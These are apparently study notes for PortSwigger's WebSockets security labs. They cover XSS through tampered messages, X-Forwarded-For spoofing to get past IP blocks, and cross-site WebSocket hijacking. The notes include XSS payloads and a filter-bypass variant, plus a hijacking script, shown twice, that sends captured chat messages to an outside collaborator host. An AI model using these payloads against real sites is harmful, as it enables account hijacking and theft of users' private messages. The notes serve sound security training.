# WebSockets Security

https://portswigger.net/web-security/websockets/what-are-websockets

https://portswigger.net/web-security/websockets#manipulating-websocket-traffic

---

# WebSockets security vulnerabilities

In principle, practically any web security vulnerability might arise in relation to WebSockets:

- User-supplied input transmitted to the server might be processed in unsafe ways, leading to vulnerabilities such as SQL injection or XML external entity injection.
- Some blind vulnerabilities reached via WebSockets might only be detectable using out-of-band (OAST) techniques.
- If attacker-controlled data is transmitted via WebSockets to other application users, then it might lead to XSS or other client-side vulnerabilities.

---

# 1) Manipulating WebSocket messages to exploit vulnerabilities

The majority of input-based vulnerabilities affecting WebSockets can be found and exploited by tampering with the contents of WebSocket messages.

Example:

client → server

```json
{"message":"Hello Carlos"}
```

Rendered in browser:

```html
<td>Hello Carlos</td>
```

---

If no filtering exists:

```json
{"message":"<img src=x onerror=alert(1)>"}
```

---

# 2) Manipulating the WebSocket handshake to exploit vulnerabilities

Some WebSockets vulnerabilities can only be found and exploited by manipulating the WebSocket handshake.

These include:

- Misplaced trust in HTTP headers (example: X-Forwarded-For)
- Flaws in session handling (handshake defines session context)
- Custom headers abuse (example: RoleId header)

---

Example header injection:

```http
X-Forwarded-For: 1.1.0.0
```

---

# 3) Cross-site WebSocket hijacking (CSWSH)

Victim is logged in → attacker forces WebSocket connection → browser automatically sends cookies → attacker can read/write messages.

---

Example attack script:

```html
<script>

var ws = new WebSocket('wss://LAB/chat');

ws.onopen = function(){
    ws.send('READY');
};

ws.onmessage = function(event){
    fetch('https://collaborator.oastify.com',{
        method:'POST',
        mode:'no-cors',
        body:event.data
    });
};

</script>
```

---

# Lab: Manipulating WebSocket messages to exploit vulnerabilities

Handshake:

```http
GET /chat HTTP/1.1
Upgrade: websocket
Connection: Upgrade
Cookie: session=...
Sec-WebSocket-Key: ...
```

---

Message testing:

```text
<h1>hi</h1>
```

If encoded:

```text
&lt;h1&gt;hi&lt;/h1&gt;
```

---

XSS payload:

```html
<img src=x onerror='alert()'>
```

---

Fix:

replace encoded characters:

```text
&lt; &gt; → < >
```

---

# Lab: Manipulating WebSocket handshake to exploit vulnerabilities

---

Blocked payload:

```html
<img src=x onerror=alert(1)>
```

---

Bypass IP restriction:

```http
X-Forwarded-For: 1.1.0.0
```

---

Bypass filter:

```html
<img src=x ONeRrOr=alert`1`>
```

---

Explanation:

```text
alert`1` → tagged template literal → executes alert("1")
```

---

Reconnect with new IP:

```http
X-Forwarded-For: 1.1.0.1
```

---

# Lab: Cross-site WebSocket hijacking (CSWSH)

Exploit:

```html
<script>

var ws = new WebSocket('wss://LAB/chat');

ws.onopen = function(){
    ws.send('READY');
};

ws.onmessage = function(event){
    fetch('https://collaborator.oastify.com',{
        method:'POST',
        mode:'no-cors',
        body:event.data
    });
};

</script>
```

---

# How to secure WebSockets

- use `wss://`
- do not use user-controlled URLs
- protect handshake from CSRF
- treat all WebSocket data as untrusted
- validate input server-side and client-side
